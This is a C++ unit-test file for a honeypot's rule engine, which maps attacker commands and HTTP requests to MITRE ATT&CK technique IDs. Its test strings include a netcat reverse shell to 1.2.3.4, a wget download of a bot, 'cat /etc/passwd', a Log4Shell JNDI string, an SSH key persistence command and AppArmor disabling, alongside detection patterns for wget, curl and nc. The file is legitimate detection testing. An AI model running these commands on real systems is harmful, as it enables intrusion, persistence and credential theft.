#include <arapuca/enrich/mitre_mapper.hpp>

#include <gtest/gtest.h>

#include <string>
#include <string_view>

namespace {

using arapuca::core::EventType;
using arapuca::enrich::MitreError;
using arapuca::enrich::MitreMapper;

/// Technique for a subject, or a readable marker when nothing matched.
///
/// Dereferencing the optional directly would make a missing match crash the
/// test binary instead of failing the assertion, which hides which case broke.
std::string technique_of(const MitreMapper& mapper, EventType type, std::string_view subject) {
    const auto result = mapper.match(type, subject);
    EXPECT_TRUE(result.has_value()) << "no rule matched: " << subject;
    return result.value_or(arapuca::core::Mitre{"<no match>", "", ""}).technique_id;
}

MitreMapper small() {
    return MitreMapper::from_yaml(R"(
rules:
  - id: transfer
    technique_id: T1105
    technique: Ingress Tool Transfer
    tactic: Command and Control
    event_types: [ssh.command]
    match: regex
    pattern: "\\b(wget|curl)\\b"
  - id: sysinfo
    technique_id: T1082
    technique: System Information Discovery
    tactic: Discovery
    event_types: [ssh.command]
    pattern: "uname"
  - id: brute
    technique_id: T1110
    technique: Brute Force
    tactic: Credential Access
    event_types: [ssh.auth_attempt]
    match: regex
    pattern: ".*"
)");
}

TEST(MitreMapper, EmptyDocumentIsValid) {
    EXPECT_EQ(0U, MitreMapper::from_yaml("").size());
}

TEST(MitreMapper, LoadsRules) {
    EXPECT_EQ(3U, small().size());
}

TEST(MitreMapper, MatchesACommand) {
    const auto result = small().match(EventType::SshCommand, "wget http://example.com/x.sh");
    ASSERT_TRUE(result.has_value());
    // value_or rather than operator-> or value(): the optional access check
    // cannot follow the early return inside ASSERT_TRUE, and a default
    // constructed Mitre fails the comparisons below just as clearly.
    const auto mitre = result.value_or(arapuca::core::Mitre{});
    EXPECT_EQ("T1105", mitre.technique_id);
    EXPECT_EQ("Command and Control", mitre.tactic);
}

TEST(MitreMapper, EventTypeIsPartOfTheMatch) {
    // The same text under a different event type must not match a rule scoped
    // to ssh.command, or the dashboards fill up with nonsense.
    EXPECT_FALSE(small().match(EventType::HttpRequest, "wget something").has_value());
}

TEST(MitreMapper, BestMatchWinsRegardlessOfFileOrder) {
    const auto mapper = MitreMapper::from_yaml(R"(
rules:
  - id: general
    technique_id: T1059.004
    technique: Unix Shell
    tactic: Test
    pattern: "x"
  - id: specific
    technique_id: T1496
    technique: Resource Hijacking
    tactic: Test
    pattern: "xmrig"
)");
    // The general rule is listed first and matches too, but the specific
    // rule covers more of the command, so it wins. File order is only a
    // tie-break, never the decision.
    const auto result = mapper.match(EventType::SshCommand, "./xmrig --donate 0");
    ASSERT_TRUE(result.has_value());
    EXPECT_EQ("T1496", result.value_or(arapuca::core::Mitre{}).technique_id);
}

TEST(MitreMapper, EarliestMatchInTheSubjectWins) {
    const auto mapper = MitreMapper::from_yaml(R"(
rules:
  - id: shell
    technique_id: T1059.004
    technique: Unix Shell
    tactic: Test
    pattern: "/bin/sh"
  - id: netcat
    technique_id: T1095
    technique: Non-Application Layer Protocol
    tactic: Test
    pattern: "nc"
)");
    // `nc -e /bin/sh` is a reverse shell over a raw socket first: the netcat
    // rule matches at the start of the command, the shell rule only at its
    // argument. Same shape as the shipped netcat-channel rule.
    const auto result = mapper.match(EventType::SshCommand, "nc -e /bin/sh 1.2.3.4 9");
    ASSERT_TRUE(result.has_value());
    EXPECT_EQ("T1095", result.value_or(arapuca::core::Mitre{}).technique_id);
}

TEST(MitreMapper, SameSpanFallsBackToFileOrder) {
    const auto mapper = MitreMapper::from_yaml(R"(
rules:
  - id: first
    technique_id: T1059.004
    technique: Unix Shell
    tactic: Test
    pattern: "id"
  - id: second
    technique_id: T1087.001
    technique: Account Discovery
    tactic: Test
    pattern: "id"
)");
    // Both rules match the same span, so the first in the file wins.
    const auto result = mapper.match(EventType::SshCommand, "id");
    ASSERT_TRUE(result.has_value());
    EXPECT_EQ("T1059.004", result.value_or(arapuca::core::Mitre{}).technique_id);
}

TEST(MitreMapper, NoMatchIsNormal) {
    EXPECT_FALSE(small().match(EventType::SshCommand, "cd /tmp").has_value());
}

TEST(MitreMapper, MatchingIsCaseInsensitiveByDefault) {
    EXPECT_TRUE(small().match(EventType::SshCommand, "UNAME -A").has_value());
}

TEST(MitreMapper, CaseSensitiveWhenRequested) {
    const auto mapper = MitreMapper::from_yaml(R"(
rules:
  - id: exact
    technique_id: T1000
    technique: Test
    tactic: Test
    pattern: "XMRig"
    case_sensitive: true
)");
    EXPECT_TRUE(mapper.match(EventType::SshCommand, "run XMRig now").has_value());
    EXPECT_FALSE(mapper.match(EventType::SshCommand, "run xmrig now").has_value());
}

TEST(MitreMapper, PrefixAndEqualsKinds) {
    const auto mapper = MitreMapper::from_yaml(R"(
rules:
  - id: prefixed
    technique_id: T1000
    technique: Prefix
    tactic: Test
    match: prefix
    pattern: "sudo "
  - id: exact
    technique_id: T2000
    technique: Equals
    tactic: Test
    match: equals
    pattern: "exit"
)");
    EXPECT_EQ("T1000", technique_of(mapper, EventType::SshCommand, "sudo su -"));
    EXPECT_FALSE(mapper.match(EventType::SshCommand, "echo sudo ").has_value());
    EXPECT_EQ("T2000", technique_of(mapper, EventType::SshCommand, "exit"));
    EXPECT_FALSE(mapper.match(EventType::SshCommand, "exit 0").has_value());
}

TEST(MitreMapper, RuleWithoutEventTypesAppliesEverywhere) {
    const auto mapper = MitreMapper::from_yaml(R"(
rules:
  - id: anywhere
    technique_id: T1000
    technique: Anywhere
    tactic: Test
    pattern: "secret"
)");
    EXPECT_TRUE(mapper.match(EventType::SshCommand, "cat secret").has_value());
    EXPECT_TRUE(mapper.match(EventType::HttpRequest, "/secret").has_value());
}

TEST(MitreMapper, MissingRequiredFieldIsRejectedWithTheRuleId) {
    try {
        (void)MitreMapper::from_yaml("rules:\n  - id: broken\n    technique: No Id\n");
        FAIL() << "expected MitreError";
    } catch (const MitreError& error) {
        EXPECT_NE(std::string::npos, std::string(error.what()).find("broken"));
    }
}

TEST(MitreMapper, UnknownMatchKindIsRejected) {
    EXPECT_THROW(
        {
            (void)MitreMapper::from_yaml(
                "rules:\n  - id: r\n    technique_id: T1\n    technique: T\n"
                "    match: fuzzy\n    pattern: x\n");
        },
        MitreError);
}

TEST(MitreMapper, UnknownEventTypeIsRejected) {
    EXPECT_THROW(
        {
            (void)MitreMapper::from_yaml(
                "rules:\n  - id: r\n    technique_id: T1\n    technique: T\n"
                "    event_types: [ssh.telepathy]\n    pattern: x\n");
        },
        MitreError);
}

// A broken regex has to fail at load, which is startup, rather than on the
// session thread while an attacker is typing.
TEST(MitreMapper, InvalidRegexFailsAtLoadTime) {
    EXPECT_THROW(
        {
            (void)MitreMapper::from_yaml(
                "rules:\n  - id: r\n    technique_id: T1\n    technique: T\n"
                "    match: regex\n    pattern: \"([unclosed\"\n");
        },
        MitreError);
}

TEST(MitreMapper, MalformedYamlIsRejected) {
    EXPECT_THROW({ (void)MitreMapper::from_yaml("rules: [unclosed\n"); }, MitreError);
}

// A value of the wrong YAML type used to escape as a raw YAML::BadConversion
// from inside parse_rule: from_yaml only wrapped YAML::Load. It is a rule
// error like any other, so it comes back as a MitreError naming the rule.
TEST(MitreMapper, MistypedRuleValuesAreRejectedAsMitreErrors) {
    EXPECT_THROW(
        {
            (void)MitreMapper::from_yaml(
                "rules:\n  - id: r\n    technique_id: T1110\n    technique: T\n    tactic: Y\n"
                "    pattern: x\n    case_sensitive: banana\n");
        },
        MitreError);
    EXPECT_THROW(
        {
            (void)MitreMapper::from_yaml(
                "rules:\n  - id: r\n    technique_id: T1110\n    technique: T\n    tactic: Y\n"
                "    pattern: [a, b]\n");
        },
        MitreError);
    try {
        (void)MitreMapper::from_yaml(
            "rules:\n  - id: mistyped\n    technique_id: T1110\n    technique: T\n    tactic: Y\n"
            "    pattern: x\n    case_sensitive: banana\n");
        FAIL() << "expected MitreError";
    } catch (const MitreError& error) {
        EXPECT_NE(std::string::npos, std::string(error.what()).find("rule 0"));
    }
}

TEST(MitreMapper, NonSequenceRulesAreRejected) {
    EXPECT_THROW({ (void)MitreMapper::from_yaml("rules:\n  a: b\n"); }, MitreError);
}

// A misspelled key must not silently drop the field it was meant to be: the
// rule still loads, and the unknown key is reported. The warning goes to the
// log, so the test pins the load behaviour, not the log line.
TEST(MitreMapper, UnknownKeysAreIgnoredAndTheRuleStillLoads) {
    const auto mapper = MitreMapper::from_yaml(
        "ruels: 1\n"
        "rules:\n"
        "  - id: transfer\n"
        "    technique_id: T1105\n"
        "    technique: Ingress Tool Transfer\n"
        "    tactic: Command and Control\n"
        "    event_types: [ssh.command]\n"
        "    pattern: \"wget\"\n"
        "    tehnic: Ingress Tool Transfer\n");
    EXPECT_EQ(1U, mapper.size());
    EXPECT_TRUE(mapper.match(EventType::SshCommand, "wget http://example.com/x").has_value());
}

// Attacker input is bounded before it reaches a matcher, so worst case cost
// per event stays flat no matter how long the command line is.
TEST(MitreMapper, LongSubjectIsCappedNotRejected) {
    const std::string padding(MitreMapper::kMaxSubject * 4, 'a');
    const auto mapper = small();
    EXPECT_FALSE(mapper.match(EventType::SshCommand, padding + "wget").has_value());
    EXPECT_TRUE(mapper.match(EventType::SshCommand, "wget " + padding).has_value());
}

TEST(MitreMapper, ShippedRulesFileLoadsAndCoversTheSeedTechniques) {
    const auto mapper = MitreMapper::from_file(std::string(ARAPUCA_CONFIG_DIR) + "/mitre.yaml");
    EXPECT_GT(mapper.size(), 15U);

    EXPECT_EQ("T1110", technique_of(mapper, EventType::SshAuthAttempt, "root"));
    EXPECT_EQ("T1105",
              technique_of(mapper, EventType::SshCommand, "cd /tmp; wget http://1.2.3.4/bot"));
    EXPECT_EQ("T1082", technique_of(mapper, EventType::SshCommand, "uname -a"));
    EXPECT_EQ("T1087.001", technique_of(mapper, EventType::SshCommand, "whoami"));
    EXPECT_EQ("T1070.003", technique_of(mapper, EventType::SshCommand, "history -c"));
    EXPECT_EQ("T1053.003", technique_of(mapper, EventType::SshCommand, "crontab -l"));
    EXPECT_EQ("T1046", technique_of(mapper, EventType::SshCommand, "netstat -antp"));
    EXPECT_EQ("T1496", technique_of(mapper, EventType::SshCommand, "./xmrig -o pool"));
    EXPECT_EQ("T1003.008", technique_of(mapper, EventType::SshCommand, "cat /etc/passwd"));
    EXPECT_EQ("T1552.001", technique_of(mapper, EventType::HttpRequest, "/.env"));
    EXPECT_EQ("T1098.004",
              technique_of(mapper, EventType::SshCommand, "echo key >> ~/.ssh/authorized_keys"));
    EXPECT_EQ("T1110", technique_of(mapper, EventType::TelnetAuthAttempt, "root"));
    EXPECT_EQ("T1021.004", technique_of(mapper, EventType::SshChannelDenied, "direct-tcpip"));
    // The coverage added on 8 December 2026.
    EXPECT_EQ("T1105", technique_of(mapper, EventType::SshCommand, "aria2c http://x/y"));
    EXPECT_EQ("T1095", technique_of(mapper, EventType::SshCommand, "nc -e /bin/sh 1.2.3.4 9"));
    EXPECT_EQ("T1059", technique_of(mapper, EventType::SshCommand, "python3 -c 'import os'"));
    EXPECT_EQ("T1543.002", technique_of(mapper, EventType::SshCommand, "systemctl enable x"));
    EXPECT_EQ("T1037.004", technique_of(mapper, EventType::SshCommand, "echo x >> /etc/rc.local"));
    EXPECT_EQ("T1082", technique_of(mapper, EventType::SshCommand, "printenv"));
    EXPECT_EQ("T1562.001",
              technique_of(mapper, EventType::SshCommand, "systemctl disable apparmor"));
    // HTTP subjects: a path, a query, a body, a user agent.
    EXPECT_EQ("T1552.001", technique_of(mapper, EventType::HttpRequest, "/docker-compose.yml"));
    EXPECT_EQ("T1595.003", technique_of(mapper, EventType::HttpRequest, "/server-status"));
    EXPECT_EQ("T1190",
              technique_of(mapper, EventType::HttpRequest, "cmd=cd /tmp; wget http://x/y"));
    EXPECT_EQ("T1190", technique_of(mapper, EventType::HttpRequest, "${jndi:ldap://x/a}"));
    EXPECT_EQ("T1595.002", technique_of(mapper, EventType::HttpRequest, "Mozilla/5.0 zgrab/0.x"));
    EXPECT_FALSE(mapper.match(EventType::HttpRequest, "Mozilla/5.0 (X11; Linux)").has_value());
    // `free` is an English word, not only a command: "feel free" is an echo,
    // not system information discovery. The command itself still maps.
    EXPECT_FALSE(mapper.match(EventType::SshCommand, "echo feel free").has_value());
    EXPECT_FALSE(mapper.match(EventType::SshCommand, "echo a free trial").has_value());
    EXPECT_EQ("T1082", technique_of(mapper, EventType::SshCommand, "free -h"));
    EXPECT_EQ("T1082", technique_of(mapper, EventType::SshCommand, "uname -a; free"));
    EXPECT_EQ("T1082", technique_of(mapper, EventType::SshCommand, "sudo free -m"));
    // Process discovery needs a word boundary at the end too: pgrepfoo is
    // not pgrep, and topfoo is not top.
    EXPECT_EQ("T1057", technique_of(mapper, EventType::SshCommand, "ps aux"));
    EXPECT_EQ("T1057", technique_of(mapper, EventType::SshCommand, "top -b -n 1"));
    EXPECT_EQ("T1057", technique_of(mapper, EventType::SshCommand, "pgrep -a sshd"));
    EXPECT_FALSE(mapper.match(EventType::SshCommand, "pgrepfoo").has_value());
    EXPECT_FALSE(mapper.match(EventType::SshCommand, "topfoo").has_value());
    // The four `.*` rules are deliberate defaults: the event type is the
    // signal, so any subject of that type maps. Best match keeps them last:
    // a real rule matches earlier in the subject, or covers more of it.
    EXPECT_EQ("T1110", technique_of(mapper, EventType::SshAuthAttempt, "anything at all"));
    EXPECT_EQ("T1105", technique_of(mapper, EventType::CaptureDownload, "anything at all"));
    EXPECT_EQ("T1021.004", technique_of(mapper, EventType::SshChannelDenied, "anything at all"));
    EXPECT_EQ("T1095", technique_of(mapper, EventType::SshCommand, "nc -e /bin/sh 1.2.3.4 9"));
}

// Telnet events are mapped with their own types. A rule written for an SSH
// type covers the Telnet one too, and a rule naming only a Telnet type,
// which used to load and never fire, now fires on Telnet and only there.
TEST(MitreMapper, TelnetTypesMatchTheirOwnAndTheSshRules) {
    const auto mapper = MitreMapper::from_yaml(R"(
rules:
  - { id: ssh-only, technique_id: T1082, technique: A, tactic: Discovery,
      event_types: [ssh.command], pattern: uname }
  - { id: telnet-only, technique_id: T1057, technique: B, tactic: Discovery,
      event_types: [telnet.command], pattern: ps }
)");
    EXPECT_EQ("T1082", technique_of(mapper, EventType::TelnetCommand, "uname -a"));
    EXPECT_EQ("T1057", technique_of(mapper, EventType::TelnetCommand, "ps"));
    EXPECT_FALSE(mapper.match(EventType::SshCommand, "ps").has_value());
}

/// Whether the mapper refuses a rule file with a MitreError.
bool refuses(const char* yaml) {
    try {
        (void)MitreMapper::from_yaml(yaml);
    } catch (const MitreError&) {
        return true;
    }
    return false;
}

TEST(MitreMapper, MalformedIdsMissingTacticsAndRepeatsAreRejected) {
    // Two rules with one id: one string over two lines.
    const char* const repeated_id =
        "rules:\n  - { id: a, technique_id: T1110, technique: X, tactic: Y, pattern: p }\n"
        "  - { id: a, technique_id: T1105, technique: Z, tactic: Y, pattern: q }\n";
    for (const char* yaml :
         {"rules:\n  - { id: a, technique_id: T110, technique: X, tactic: Y, pattern: p }\n",
          "rules:\n  - { id: a, technique_id: T1110.1, technique: X, tactic: Y, pattern: p }\n",
          "rules:\n  - { id: a, technique_id: t1110, technique: X, tactic: Y, pattern: p }\n",
          "rules:\n  - { id: a, technique_id: T1110, technique: X, pattern: p }\n",
          repeated_id}) {
        EXPECT_TRUE(refuses(yaml)) << yaml;
    }
    EXPECT_NO_THROW((void)MitreMapper::from_yaml(
        "rules:\n  - { id: a, technique_id: T1059.004, technique: X, tactic: Y, pattern: p }\n"));
}

}  // namespace
